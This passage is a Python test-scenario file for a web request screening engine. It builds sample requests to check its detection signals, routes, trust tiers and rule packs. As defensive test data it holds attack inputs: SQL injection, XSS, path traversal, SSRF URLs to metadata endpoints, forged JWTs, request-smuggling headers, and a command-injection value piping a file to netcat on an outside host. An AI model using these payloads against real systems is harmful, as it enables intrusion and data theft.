"""Scenarios written by hand, one or more for each feature of the engine. README.md says how to add one."""
from __future__ import annotations

import base64
import json
from typing import Dict, List
from unittest import mock

from oluso.challenge import PASS_COOKIE, Challenges, solve
from oluso.policy import load_policy
from oluso.request import Request
from oluso.store import MemoryStore
from tests.helpers import ANDROID_WEBVIEW, CHROME_121, CHROME_159, IPHONE_SAFARI_15, chrome_headers

from .record import NOW, almost

SALT = "a test salt"
SECRET = "a test secret of 32 characters.."
HOST = "app.example.com"
ALICE, BOB, EVE = "203.0.113.10", "203.0.113.20", "198.51.100.66"
JSON = {"Content-Type": "application/json"}
FORM = {"Content-Type": "application/x-www-form-urlencoded"}


def policy(**extra) -> dict:
    return {"version": "test-1", "mode": "enforce", **extra}


def pack(*rules, **extra) -> dict:
    return {"name": "test-pack", "version": "1", "rules": list(rules), **extra}


def rule(rule_id: str, when: dict, stops: dict = None, weight: int = 60, **extra) -> dict:
    return {"id": rule_id, "version": 1, "description": f"The rule {rule_id}.", "weight": weight, "when": when,
            "examples": {"stops": [stops or {"path": "/"}]}, **extra}


def limit(name: str, by: str, most: int, window: int = 600, **extra) -> dict:
    return {"name": name, "by": by, "max": most, "window": window, **extra}


class Scene:
    """A scenario being written. Each call adds a step and moves the clock on by a second."""

    def __init__(self, name: str, about: str, policy_: dict = None, rulepack=None, engines: List[dict] = None,
                 event: bool = True, **options):
        self.name, self.about, self.event = name, about, event
        self.at = NOW
        self.engines = engines or [{"policy": policy_ or policy(), **({"rulepack": rulepack} if rulepack else {}),
                                    **({"options": options} if options else {})}]
        self.steps: List[dict] = []

    def add(self, do: str, **given) -> int:
        self.steps.append({"do": do, "at": self.at, **{k: v for k, v in given.items() if v is not None}})
        self.at += 1
        return len(self.steps) - 1

    @staticmethod
    def request(path: str = "/", method: str = "GET", host: str = HOST, headers=None, **options) -> dict:
        options.setdefault("ip", ALICE)
        return {"method": method, "host": host, "path": path,
                "headers": chrome_headers() if headers is None else headers, "options": options}

    def decide(self, path: str = "/", method: str = "GET", host: str = HOST, headers=None, action=None, target=None,
               account=None, keys=None, engine=None, needs_account=None, **options) -> int:
        return self.add("decide", engine=engine, action=action, target=target, account=account, keys=keys,
                        needs_account=needs_account, event=self.event or None,
                        request=self.request(path, method, host, headers, **options))

    def record(self, of: int, status: int = 200, outcome=None, keys=None) -> int:
        return self.add("record", of=of, status=status, outcome=outcome, keys=keys,
                        engine=self.steps[of].get("engine"))

    def visit(self, *args, status: int = 200, outcome=None, learned=None, **kwargs) -> int:
        """A request and the app's answer to it."""
        of = self.decide(*args, **kwargs)
        self.record(of, status, outcome, learned)
        return of

    def wait(self, seconds) -> None:
        self.at += seconds

    def data(self) -> dict:
        return {"name": self.name, "about": self.about, "engines": self.engines, "steps": self.steps}


# What a request carries

def _jwt(header: dict, signature: str = "c2lnbmF0dXJl") -> str:
    def part(data):
        return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).decode().rstrip("=")
    return f"{part(header)}.{part({'sub': '1'})}.{signature}"


def signals() -> List[Scene]:
    found = []

    def one(key: str, *requests, policy_=None, rulepack=None, about=None):
        scene = Scene(key, about or f"What raises {key}, and what doesn't", policy_, rulepack)
        for given in requests:
            scene.decide(**given)
        found.append(scene)

    def ua(value, **extra):
        return {"headers": {"User-Agent": value, "Accept-Language": "en", **extra}}

    def body(value, method="POST", path="/items", **headers):
        text = value if isinstance(value, str) else json.dumps(value, ensure_ascii=False)
        kind = {} if "Content_Type" in headers else JSON
        return {"path": path, "method": method, "body": text,
                "headers": chrome_headers(**kind, **{k.replace("_", "-"): v for k, v in headers.items()})}

    def form(text, path="/items"):
        return {"path": path, "method": "POST", "body": text, "headers": chrome_headers(**FORM)}

    def without(*names, **extra):
        return {"headers": {k: v for k, v in chrome_headers(**extra).items() if k not in names}}

    one("ordinary", {}, {"path": "/search", "query": "q=blue+shirt&page=2"},
        body({"name": "Blue shirt", "price": 12.5}),
        form("name=Blue+shirt&size=M"), {"headers": {"User-Agent": IPHONE_SAFARI_15, "Accept-Language": "en"}},
        {"headers": {"User-Agent": ANDROID_WEBVIEW, "Accept-Language": "en"}},
        about="Ordinary requests from ordinary browsers raise nothing")
    one("ua_missing", {"headers": {}}, {"headers": {"User-Agent": ""}}, {"headers": {}, "headers_complete": False})
    one("ua_attack_tool", ua("sqlmap/1.8#stable (https://sqlmap.org)"), ua("Nuclei - Open-source project"),
        ua("Mozilla/5.0 (compatible; Nmap Scripting Engine)"))
    one("ua_forged", ua("Mozilla/5.0 (X11; Linux) SomeBot"), ua("Mozilla/5.0"),
        ua("Mozilla/5.0 (compatible; ExampleBot/1.0; +https://example.com/bot)"))
    one("campaign_user_agents", ua("Mozilla/5.0 (Example Campaign)"), ua("Mozlila/5.0 (X11; Linux) Gecko"),
        ua("EXAMPLE-SCANNER/2"), ua("Example-Automaton/1"), ua("example-tool/3"), rulepack={
            "name": "campaign", "version": "1", "extends": "oluso:default",
            "bad_user_agents": ["Mozilla/5.0 (Example Campaign)"],
            "bad_user_agent_markers": ["mozlila/", "example-scanner"],
            "automation_markers": ["example-automaton"], "tool_user_agent_prefixes": ["example-tool"]},
        about="User agents that a business's own rule pack names")
    one("ua_automation", ua(CHROME_159.replace("Chrome/", "HeadlessChrome/")), without(**{
        "Sec-Ch-Ua": '"HeadlessChrome";v="159", "Chromium";v="159"'}))
    one("ua_tool", ua("curl/8.5.0"), ua("python-requests/2.32.0"), ua("Go-http-client/2.0"), ua("ExampleApp/3.1"))
    one("ua_stale_browser", {"headers": chrome_headers(CHROME_121)},
        ua("Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"),
        ua("Opera/9.80 (Windows NT 6.1) Presto/2.12.388 Version/12.18"),
        ua("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:60.0) Gecko/20100101 Firefox/60.0"))
    one("ua_impossible_version", {"headers": chrome_headers(CHROME_159.replace("159.0.0.0", "159.0.6099.1"))},
        {"headers": chrome_headers(CHROME_159.replace("159.0.0.0", "159.0.0"))})
    one("ua_header_mismatch", ua("curl/8.5.0", **{"Sec-Fetch-Site": "same-origin"}))
    one("no_accept_language", without("Accept-Language"), dict(without("Accept-Language"), headers_complete=False))
    one("no_fetch_metadata", without("Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest"))
    one("origin_without_fetch_metadata", dict(without("Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest",
                                                      Origin="https://app.example.com"), method="POST"))
    one("fetch_metadata_mismatch",
        {"headers": chrome_headers(**{"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "empty"})},
        {"headers": chrome_headers(**{"Sec-Fetch-Site": "sideways"})},
        {"headers": chrome_headers(**{"Sec-Fetch-Site": "same-origin", "Origin": "https://other.example.net"}),
         "method": "POST"},
        {"headers": chrome_headers(**{"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"}), "method": "POST"})
    one("client_hints_mismatch", {"headers": chrome_headers(platform='"macOS"')},
        {"headers": chrome_headers(**{"Sec-Ch-Ua-Mobile": "?1"})},
        {"headers": chrome_headers(**{"Sec-Ch-Ua": '"Chromium";v="120", "Google Chrome";v="120"'})})
    one("client_hints_missing", dict(without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"), scheme="https"),
        dict(without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"), scheme="http"),
        without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"))
    one("scanner_path", {"path": "/.env"}, {"path": "/wp-login.php"}, {"path": "/%2eenv"},
        {"path": "/static/../.git/config"},
        {"path": "/environment"}, {"path": "/a/.git/HEAD"})
    one("injection_probe", {"path": "/search", "query": "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"},
        {"path": "/search", "query": "q=%7B%7B7*7%7D%7D"}, {"path": "/files", "query": "name=..%2F..%2Fetc%2Fpasswd"},
        {"path": "/files", "query": "name=..%5C..%5Cwindows%5Cwin.ini"},
        body({"user": {"$ne": None}}), {"path": "/search", "query": "user[$gt]="},
        body({"bio": "<img src=x onerror=alert(1)>"}), {"path": "/search", "query": "q=\uff1cscript\uff1ealert(1)"},
        body({"price": "$20 or $30", "note": "a < b and c > d"}))
    one("sql_injection", {"path": "/items", "query": "id=1%27%20OR%20%271%27=%271"},
        {"path": "/items", "query": "id=1+UNION+SELECT+username,password+FROM+users--"},
        {"path": "/items", "query": "id=1;+DROP+TABLE+users"}, {"path": "/items/1' AND SLEEP(5)-- "},
        body({"email": "a@example.com' OR 1=1--"}), form("id=1%252527%20OR%201=1"),
        body({"note": "Select one or two from the menu, and drop by the table"}))
    one("sql_probe", {"path": "/items", "query": "id=5%27"}, {"path": "/items", "query": "id=5%22"},
        {"path": "/items", "query": "name=O%27Brien"}, {"path": "/items", "query": "id=1+AND+1=1"})
    one("command_injection", {"path": "/ping", "query": "host=example.com;cat+/etc/passwd"},
        {"path": "/ping", "query": "host=$(id)"}, {"path": "/ping", "query": "host=`whoami`"},
        body({"file": "report.pdf | nc 203.0.113.9 4444"}), body({"note": "salt; pepper | cumin"}))
    one("crlf_injection", {"path": "/go", "query": "to=/home%0d%0aSet-Cookie:%20a=1"},
        {"path": "/go", "query": "to=/home%0aLocation:%20https://example.com"}, body({"note": "one\r\ntwo: three"}))
    one("parameter_flood", {"path": "/search", "query": "&".join(f"p{i}=1" for i in range(101))},
        {"path": "/search", "query": "&".join(f"p{i}=1" for i in range(99))},
        body({f"k{i}": 1 for i in range(120)}))
    one("unread_input", dict(body('{"a": 1'), body_complete=False), body("[" * 40 + "]" * 40),
        body("[" + ",".join("1" for _ in range(2010)) + "]"), body('{"a": 1'))
    one("oob_callback", body({"site": "https://a.dnslog.cn/x"}), {"path": "/contact", "query": "email=a@b.dnslog.cn"},
        body({"site": "https://notdnslog.example.com/"}))
    one("oob_callback_shape", body({"url": "https://d4r1tkqe0h7v2m9c3b5aybndrfg8ejkmc.cb.example.net/"}))
    one("callback_to_sender", dict(body({"url": "http://203.0.113.10:8000/x"})),
        dict(body({"url": "http://203.0.113.10:8000/x"}), ip=BOB), body({"url": "http://3405803786/"}),
        body({"url": "http://[::ffff:203.0.113.10]/"}), dict(body({"url": "http://[2001:db8::5]/"}), ip="2001:db8::5"))
    one("single_label_url", body({"url": "http://intranetbox/"}), body({"url": "http://localhost:8080/"}))
    one("ip_literal_url", body({"url": "http://8.8.8.8/"}), body({"url": "http://134744072/"}))
    one("deserialization_probe", body({"data": "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="}),
        {"headers": chrome_headers(Cookie="state=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==")},
        body({"data": "gAJ9Lg=="}), body({"data": 'O:8:"stdClass":1:{s:1:"a";i:1;}'}))
    one("prototype_pollution", body('{"__proto__": {"admin": true}}'),
        body('{"constructor": {"prototype": {"admin": true}}}'), {"path": "/items", "query": "__proto__[admin]=1"},
        body({"proto": "a", "constructor": "Acme"}))
    one("internal_url", *[body({"url": url}) for url in (
        "http://169.254.169.254/latest/meta-data/", "http://10.0.0.5/", "http://127.0.0.1:6379/", "http://2130706433/",
        "http://0x7f.0.0.1/", "http://0177.0.0.1/", "http://127.1/", "http://[::1]/",
        "http://[::ffff:169.254.169.254]/",
        "http:\\\\10.0.0.5\\", "HTTP:/10.0.0.5/", "http://metadata.google.internal/", "gopher://example.com/_x",
        "http://user@10.0.0.5/", "http://10.0.0.5.nip.io/", "http://\uff11\uff12\uff17.0.0.1/", "http://192.0.2.7/",
        "https://hooks.example.com/oluso")])
    one("internal_url_mention", body({"note": "I set it up on http://192.168.1.10/admin and it works"}),
        body({"note": "It reads http://169.254.169.254/latest/ and stops"}))
    one("open_redirector", body({"url": "https://httpbin.org/redirect-to?url=https://example.com"}))
    one("tor", {"country": "T1"}, {"country": "DE"}, {"ip": "192.0.2.99"}, rulepack={
        "name": "tor-list", "version": "1", "extends": "oluso:default", "tor_exit_ips": ["192.0.2.99"]})
    one("datacenter", {"asn": 16509}, {"asn": 64496}, {"asn": 64497}, rulepack={
        "name": "asns", "version": "1", "extends": "oluso:default", "datacenter_asns": {"64497": "Example Hosting"}})
    one("blocked_network", {"ip": EVE}, {"ip": "2001:db8:bad::1"}, {"ip": "192.0.2.1"}, {"ip": ALICE}, rulepack={
        "name": "blocks", "version": "1", "extends": "oluso:default", "blocked_networks": [
            {"cidr": "198.51.100.0/24", "reason": "a test range", "expires": "2027-06-30"},
            {"cidr": "2001:db8:bad::/48", "reason": "a test range"},
            {"cidr": "192.0.2.0/24", "reason": "an old block", "expires": "2027-01-14"}]})
    found[-1].wait(200 * 86400)  # past June 30
    found[-1].decide(ip=EVE)
    one("jwt_tampered", *[{"headers": chrome_headers(Authorization=f"Bearer {token}")} for token in (
        _jwt({"alg": "none"}, ""), _jwt({"alg": "HS256", "kid": "../../dev/null"}),
        _jwt({"alg": "RS256", "jku": "https://example.net/keys"}), _jwt({"alg": "HS256"}, ""), _jwt({"alg": "HS256"}),
        "not.a.token")], {"headers": chrome_headers(Cookie=f"token={_jwt({'alg': 'NONE'}, '')}")})
    one("forbidden_field", body({"email": "a@example.com", "isAdmin": True}), form("email=a&is-admin=1"),
        body({"user": {"role": "owner"}}), body({"roleplay": "yes"}), {"path": "/items", "query": "is_admin=1"},
        policy_=policy(actions={"default": {"forbidden_fields": ["is_admin", "role"]}}))
    one("desync_probe", body("x=1", **{"Content_Length": "3", "Transfer_Encoding": "chunked"}),
        body("x=1", **{"Transfer_Encoding": "xchunked"}), body("x=1", **{"Transfer_Encoding": "chunked"}),
        {"method": "POST", "headers": [["User-Agent", "curl/8.5.0"], ["Content-Length", "3"], ["Content-Length", "4"]]},
        {"method": "POST", "headers": [["User-Agent", "curl/8.5.0"], ["Transfer-Encoding ", "chunked"]]})
    one("target_fragment", {"path": "/account", "fragment": True}, {"path": "/account"})
    one("crawler_unverified", {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; "
                                                         "+http://www.google.com/bot.html)"}, "ip": EVE},
        {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
         "ip": "66.249.66.1"},
        {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
         "ip": ""}, about="A crawler's name from an address it doesn't publish, and from one it does")
    return found


# Routes, trust, and the verdict

def routes() -> List[Scene]:
    kinds = Scene("kinds", "Human, machine, and decoy routes, and which one a path belongs to", policy(
        session_keys=["sid"], routes=[
            {"name": "api", "path_prefix": "/api/", "action": "api"},
            {"name": "api-admin", "path_prefix": "/api/admin/", "action": "admin"},
            {"name": "hook", "path_prefix": "/hooks/pay/", "kind": "machine", "action": "hook",
             "allow_networks": ["192.0.2.0/28", "2001:db8:1::/48"]},
            {"name": "partner", "path_prefix": "/hooks/partner/", "kind": "machine", "allow_asns": [64500]},
            {"name": "write", "path_prefix": "/items/", "methods": ["POST", "DELETE"], "action": "write"},
            {"name": "item-export", "path_prefix": "/items/{id}/export", "action": "export"},
            {"name": "trap", "path_prefix": "/old-admin/", "decoy": True}],
        actions={"api": {}, "admin": {"challenge_at": 30, "block_at": 50}, "hook": {}, "write": {}, "export": {}}),
        target_salt=SALT)
    for path in ("/api/items", "/api/admin/users", "/api", "/apiary", "/items/5", "/items/5/export", "/Items/5/Export"):
        kinds.decide(path)
    kinds.decide("/items/5", "POST")
    kinds.decide("/items/5", "GET", headers=chrome_headers(**{"X-HTTP-Method-Override": "DELETE"}))
    for ip in ("192.0.2.5", "192.0.2.99", "2001:db8:1::5", "2001:db8:2::5", ""):
        kinds.decide("/hooks/pay/1", "POST", headers={"User-Agent": "PayService/1.0"}, ip=ip)
    kinds.decide("/hooks/partner/1", "POST", headers={}, ip="192.0.2.5", asn=64500)
    kinds.decide("/hooks/partner/1", "POST", headers={}, ip="192.0.2.5", asn=64501)
    kinds.decide("/old-admin/", ip=EVE, headers=chrome_headers(Cookie="sid=s1"))
    kinds.decide("/api/items", ip=EVE)
    kinds.decide("/api/items", ip=BOB, headers=chrome_headers(Cookie="sid=s1"))
    kinds.wait(90 * 86400)
    kinds.decide("/api/items", ip=EVE)

    variants = Scene("path_variants", "Other spellings of a route's path reach the route, and are noted", policy(
        routes=[{"name": "login", "path_prefix": "/api/login/", "action": "login"}], actions={"login": {}}))
    for path in ("/api/login/", "/api/login", "/API/Login/", "//api//login/", "/api/./login/", "/api/x/../login/",
                 "/api/%6cogin/", "/api/%256cogin/", "/api/login;v=1/", "/api\\login/", "/api/login/%00",
                 "/api/lo\u0261in/"):
        variants.decide(path)

    hosts = Scene("hosts", "Host patterns, and the site each host's counters belong to", policy(
        global_limits=[limit("rate", "ip", 2)], routes=[
            {"name": "api", "hosts": ["api.example.com"], "path_prefix": "/"},
            {"name": "tenant", "hosts": ["*.shop.example.com"], "path_prefix": "/"},
            {"name": "eu", "hosts": ["*.eu.shop.example.com"], "path_prefix": "/"}]))
    for host in ("api.example.com", "API.Example.com:443", "api.example.com.", "a.shop.example.com",
        "b.shop.example.com",
                 "a.eu.shop.example.com", "shop.example.com", "junk.example.net", "other.example.net",
                 "[2001:db8::1]:8080",
                 ""):
        hosts.decide(host=host)

    modes = Scene("modes", "Shadow and enforce, for the policy and for one route", policy(mode="shadow", routes=[
        {"name": "strict", "path_prefix": "/strict/", "mode": "enforce"}], global_limits=[limit("rate", "ip", 3)]))
    for path in ("/.env", "/strict/.env", "/", "/strict/", "/", "/strict/"):
        modes.visit(path, status=404)

    trusted = Scene("trusted_networks", "A trusted network skips every check and every count", policy(
        trusted_networks=["192.0.2.0/24", "2001:db8:aaaa::/48"], global_limits=[limit("rate", "ip", 1)]))
    for ip in ("192.0.2.1", "192.0.2.1", "2001:db8:aaaa::1", "::ffff:192.0.2.9", "2001:db8:bbbb::1", ALICE):
        trusted.visit("/.env", ip=ip, status=404)
    trusted.decide("/login", action="login", target="alice", ip="192.0.2.1")

    weights = Scene("weights", "An action's own weights, thresholds, and disabled signals", policy(actions={
        "default": {"weights": {"ua_tool": 10}}, "soft": {"weights": {"ua_tool": 55}, "challenge_at": 50},
        "hard": {"weights": {"ua_tool": 90}, "block_at": 85}, "off": {"disabled": ["ua_tool", "decoy"]},
        "equal": {"challenge_at": 25, "block_at": 25, "weights": {"ua_tool": 25}}}))
    for action in (None, "soft", "hard", "off", "equal", "unheard-of"):
        weights.decide(headers={"User-Agent": "curl/8.5.0", "Accept-Language": "en"}, action=action)

    paths = Scene("known_paths", "A path the policy's known_paths doesn't have", policy(known_paths=[
        {"paths": ["/", "/about", "/products/{id}", "/static/*"]}], routes=[
            {"name": "login", "path_prefix": "/login", "action": "login"},
            {"name": "hook", "path_prefix": "/hook/", "kind": "machine"}]))
    for path in ("/", "/about", "/about/", "/About", "/products/5", "/products/5/6", "/static/a/b.css", "/login",
        "/secret",
                 "/hook/anything", "/static", "/%61bout"):
        paths.decide(path)
    by_host = Scene("known_paths_by_host", "Known paths for named hosts", policy(known_paths=[
        {"hosts": ["api.example.com"], "paths": ["/v1/*"]}], routes=[
            {"name": "api", "hosts": ["api.example.com"], "path_prefix": "/v1/"},
            {"name": "www", "hosts": ["www.example.com"], "path_prefix": "/"}]))
    for host in ("api.example.com", "www.example.com"):
        by_host.decide("/v1/items", host=host)
        by_host.decide("/v2/items", host=host)

    trust = Scene("trust", "Trust tiers, and an action that needs one", policy(actions={
        "hook": {"min_trust": 3, "below_trust": "hold"}, "mild": {"min_trust": 2, "below_trust": "challenge"},
        "hard": {"min_trust": 4, "below_trust": "block"}}), challenge_secret=SECRET)
    for account in (None, {}, {"email": "a@example.com", "identity_verified": True}, {"email_verified": True},
                    {"email_verified": True, "phone_verified": True}, {"identity_verified": True},
                    {"payment_verified": True},
                    {"approved": True}, {"identity_verified": True, "age_days": 30}, {"age_days": 400},
                    {"email": "a@example.com", "approved": True, "age_days": 29.5}):
        for action in ("hook", "mild", "hard", None):
            trust.decide("/x", "POST", action=action, account=account, needs_account=True)
    return [kinds, variants, hosts, modes, trusted, weights, paths, by_host, trust]


# Rules

def rules() -> List[Scene]:
    found = []

    def text(field: str, given, other):
        """Each text operator on one field: given(value) is a request holding value, and other one that doesn't."""
        low = "Blue Shirt"
        cases = {"equals": low, "in": ["Red", low], "prefix": "Blue", "suffix": "Shirt", "contains": "e S",
                 "matches": "^B[a-z]{1,9} S", "longer_than": 9}
        for op, value in cases.items():
            for fold in ((False, True) if op != "longer_than" else (False,)):
                yield op, {"field": field, "op": op, "value": value, **({"ignore_case": True} if fold else {})}, [
                    given(low), given("blue shirt"), given("Green hat"), other]

    def one(name: str, about: str, whens: List[dict], requests: List[dict], policy_=None):
        scene = Scene(name, about, policy_, pack(*[rule(f"test/r{i}", when, weight=1) for i, when in enumerate(whens)]))
        for given in requests:
            scene.decide(**given)
        found.append(scene)

    def query(value):
        return {"path": "/s", "query": "item=" + value.replace(" ", "+")}

    def posted(value):
        return {"path": "/s", "method": "POST", "body": json.dumps({"item": value}), "headers": chrome_headers(**JSON)}

    for field, given, other in (
            ("query:item", query, {"path": "/s"}), ("body:item", posted, {"path": "/s"}),
            ("header:X-Item", lambda v: {"headers": chrome_headers(**{"X-Item": v})}, {}),
            ("user_agent", lambda v: {"headers": {"User-Agent": v}}, {"headers": {}}),
            ("key:item", lambda v: {"keys": {"item": v}}, {"keys": {}})):
        whens, requests = [], []
        for op, when, tries in text(field, given, other):
            if field == "key:item" and when.get("ignore_case"):
                continue
            whens.append(when)
            requests = tries
        whens += [{"field": field, "op": "exists"}, {"field": field, "op": "missing"}, {"not": whens[0]}]
        one("text_" + field.replace(":", "_").lower(), f"Every text operator on {field}", whens, requests,
            policy(keys={"item": {}}))

    numbers = [{"field": "query:n", "op": op, "value": 10} for op in ("gt", "gte", "lt", "lte", "equals")] + [
        {"field": "body:n", "op": op, "value": 2.5} for op in ("gt", "gte", "lt", "lte")] + [
        {"field": "header:x-n", "op": "gt", "value": 0}, {"field": "key:n", "op": "gte", "value": 3},
        {"field": "query:n", "op": "in", "value": [10, 11]}]
    one("numbers", "Numbers compare as numbers, and text that isn't one never matches", numbers, [
        {"query": f"n={n}"} for n in ("10", "10.0", "11", "9.99", "+10", "1e1", "-3", "ten", "", "0x10", "%2010%20",
                                      "1_0", "nan", "inf", "1" * 400)] + [
        {"method": "POST", "headers": chrome_headers(**JSON), "body": b} for b in (
            '{"n": 2.5}', '{"n": "2.6"}', '{"n": true}', '{"n": null}', '{"n": [1, 9]}', '{"n": {"a": 1}}',
            '{"n": 1e400}')] + [
        {"headers": chrome_headers(**{"X-N": "5"})}, {"keys": {"n": 3}}, {"keys": {"n": "2"}}, {"keys": {"n": [3]}}],
        policy(keys={"n": {}}))
    one("method", "The method, and the one an override header asks for", [
        {"field": "method", "op": "equals", "value": "delete"}, {"field": "method", "op": "in", "value": ["PUT",
            "PATCH"]}],
        [{"method": "DELETE"}, {"method": "get"}, {"method": "POST", "headers": chrome_headers(**{
            "X-HTTP-Method-Override": "put"})}])
    one("host_path", "Hosts, and paths in their canonical spelling", [
        {"field": "host", "op": "equals", "value": "API.example.com"}, {"field": "host", "op": "suffix",
        "value": ".example.com"},
        {"field": "path", "op": "equals", "value": "/Admin/"}, {"field": "path", "op": "prefix", "value": "/v1/"},
        {"field": "path", "op": "suffix", "value": ".php"}, {"field": "path", "op": "contains", "value": "/x/"},
        {"field": "path", "op": "matches", "value": "^/v[0-9]{1,2}/"}, {"field": "path", "op": "longer_than",
        "value": 20}],
        [{"path": p, "host": h} for p, h in (("/admin", "api.example.com"), ("//ADMIN/", "example.com"), ("/v1", HOST),
                                             ("/v1/x/a.PHP", HOST), ("/v22/%78/", HOST), ("/a/b/../../admin/", HOST),
                                             ("/a-path-longer-than-twenty", HOST))])
    one("network", "Country, ASN, and address", [
        {"field": "country", "op": "in", "value": ["br", "DE"]}, {"field": "country", "op": "missing"},
        {"not": {"field": "country", "op": "equals", "value": "BR"}}, {"field": "asn", "op": "equals", "value": 64500},
        {"field": "asn", "op": "in", "value": [64501]}, {"field": "asn", "op": "missing"},
        {"field": "ip", "op": "equals", "value": ALICE}, {"field": "ip", "op": "in", "value": [BOB, "2001:DB8::1"]},
        {"field": "ip", "op": "in_network", "value": ["198.51.100.0/24", "2001:db8:5::/48"]},
        {"field": "ip", "op": "exists"}],
        [{"country": "BR", "asn": 64500}, {"country": "de", "asn": 64501, "ip": BOB}, {"country": "XX", "ip": EVE},
         {"ip": "2001:db8::1"}, {"ip": "2001:0db8:0005::9"}, {"ip": "::ffff:198.51.100.7"}, {"ip": ""}])
    one("route_action", "The route's name and the action", [
        {"field": "route", "op": "equals", "value": "login"}, {"field": "action", "op": "in", "value": ["pay",
            "login"]},
        {"field": "action", "op": "equals", "value": "PAY", "ignore_case": True}],
        [{"path": "/login"}, {"path": "/"}, {"path": "/", "action": "pay"}],
        policy(routes=[{"name": "login", "path_prefix": "/login", "action": "login"}], actions={"login": {},
            "pay": {}}))

    trust = Scene("trust", "Rules on trust, with an account, with none, and when one could matter", policy(), pack(
        rule("test/low", {"field": "trust", "op": "lt", "value": 2}, weight=5),
        rule("test/none", {"field": "trust", "op": "missing"}, weight=7),
        rule("test/high", {"all": [{"field": "path", "op": "prefix", "value": "/pay"},
                                   {"field": "trust", "op": "in", "value": [4, 5]}]}, weight=9)))
    for account in (None, {}, {"email_verified": True}, {"identity_verified": True}):
        trust.decide("/pay", account=account, needs_account=True)
        trust.decide("/", account=account, needs_account=True)

    unknown = Scene("unknown", "What a rule does when nobody can say what a field holds", policy(keys={
        "card": {}, "list": {}}), pack(*[rule(f"test/r{i}", when, weight=1) for i, when in enumerate((
            {"field": "body:item", "op": "missing"}, {"not": {"field": "body:item", "op": "equals", "value": "a"}},
            {"field": "header:x-a", "op": "missing"}, {"not": {"field": "header:x-a", "op": "exists"}},
            {"field": "key:card", "op": "missing"}, {"not": {"field": "key:card", "op": "equals", "value": "a"}},
            {"any": [{"field": "key:card", "op": "missing"}, {"field": "path", "op": "prefix", "value": "/yes"}]},
            {"all": [{"field": "key:card", "op": "missing"}, {"field": "path", "op": "prefix", "value": "/yes"}]},
            {"field": "user_agent", "op": "missing"}))]))
    for given in ({}, {"path": "/yes"}, {"headers": {}, "headers_complete": False}, {"keys": {}},
        {"keys": {"card": "a"}},
                  {"keys": {"card": ["a"]}}, {"keys": {"card": ""}}, {"method": "POST", "body": "  "},
                  {"method": "POST", "body": '{"b": 1}', "headers": chrome_headers(**JSON)},
                  {"method": "POST", "body": '{"b": 1}', "headers": chrome_headers(**JSON), "body_complete": False},
                  {"method": "POST", "body": '{"item": null}', "headers": chrome_headers(**JSON)},
                  {"method": "POST", "body": "item=a&item=b", "headers": chrome_headers(**FORM)},
                  {"method": "POST", "body": "&".join(f"item={i}" for i in range(12)) + "&item=a",
                   "headers": chrome_headers(**FORM)},
                  {"method": "POST", "body": '--B\r\nContent-Disposition: form-data; name="item"\r\n\r\na\r\n--B--\r\n',
                   "headers": chrome_headers(**{"Content-Type": "multipart/form-data; boundary=B"})}):
        unknown.decide(**given)

    probe = {"field": "path", "op": "prefix", "value": "/probe"}
    states = Scene("modes_and_weights", "Shadow rules weigh nothing; a policy can weigh a rule or switch it off",
        policy(
        actions={"default": {"weights": {"test/shadow": 90}}, "heavy": {"weights": {"test/active": 100}},
                 "off": {"disabled": ["test/active", "test/shadow"]}}), pack(
            rule("test/active", probe, {"path": "/probe"}),
            rule("test/shadow", {"any": [probe, {"field": "path", "op": "equals", "value": "/quiet"}]},
                {"path": "/probe"},
                 mode="shadow")))
    for action in (None, "heavy", "off"):
        states.decide("/probe", action=action)
        states.decide("/quiet", action=action)

    shipped = [  # one request for each rule in the community pack, and one that it leaves alone
        {"path": "/items/5", "headers": chrome_headers(**{"X-HTTP-Method-Override": "DELETE"})},
        {"path": "/", "query": "XDEBUG_SESSION_START=phpstorm"}, {"path": "/search", "query": "q=XDEBUG_SESSION_START"},
        {"path": "/files/guide.pdf", "headers": chrome_headers(Range="bytes=" + ",".join(
            f"{i}-{i + 1}" for i in range(0, 300, 2)))}, {"path": "/files/guide.pdf", "headers": chrome_headers(
                Range="bytes=0-1023")}]
    fingerprint = {"fingerprint": "0b591a4460a189e4", "weight": 60, "mode": "active", "replaces": [], "origin": None}
    community = {"name": "acme", "version": "1", "extends": "oluso:community"}
    debug = {"any": [{"field": f"query:XDEBUG_{n}", "op": "exists"} for n in (
        "SESSION_START", "SESSION", "TRIGGER", "PROFILE")]}
    for name, about, data in (
            ("community", "The community pack's own rules", community),
            ("overrides", "A business's weight, mode, and off switch for shipped rules", {**community, "overrides": {
                "oluso/byte-range-flood": {"weight": 30}, "oluso/debugger-session": {"mode": "shadow"},
                "oluso/write-disguised-as-read": {"enabled": False}}}),
            ("review_pending", "A shipped rule nobody has reviewed runs in shadow", {**community, "upstream": {
                "pack": "oluso-community", "version": "2026.12.21.1",
                "reviewed": {"oluso/debugger-session": fingerprint}}}),
            ("review_outdated", "A shipped rule whose conditions changed since its review runs in shadow", {
                **community, "upstream": {"pack": "oluso-community", "version": "2026.12.21.1", "reviewed": {
                    "oluso/debugger-session": {**fingerprint, "fingerprint": "0" * 16}}}}),
            ("replaces", "A local rule that replaces a shipped one runs alone", {**community, "rules": [
                rule("acme/debugger", {"field": "query:XDEBUG_SESSION_START", "op": "exists"},
                     {"path": "/", "query": "XDEBUG_SESSION_START=1"}, weight=10,
                     replaces=["oluso/debugger-session"])]}),
            ("same_conditions", "A local rule with a shipped rule's conditions runs once", {**community, "rules": [
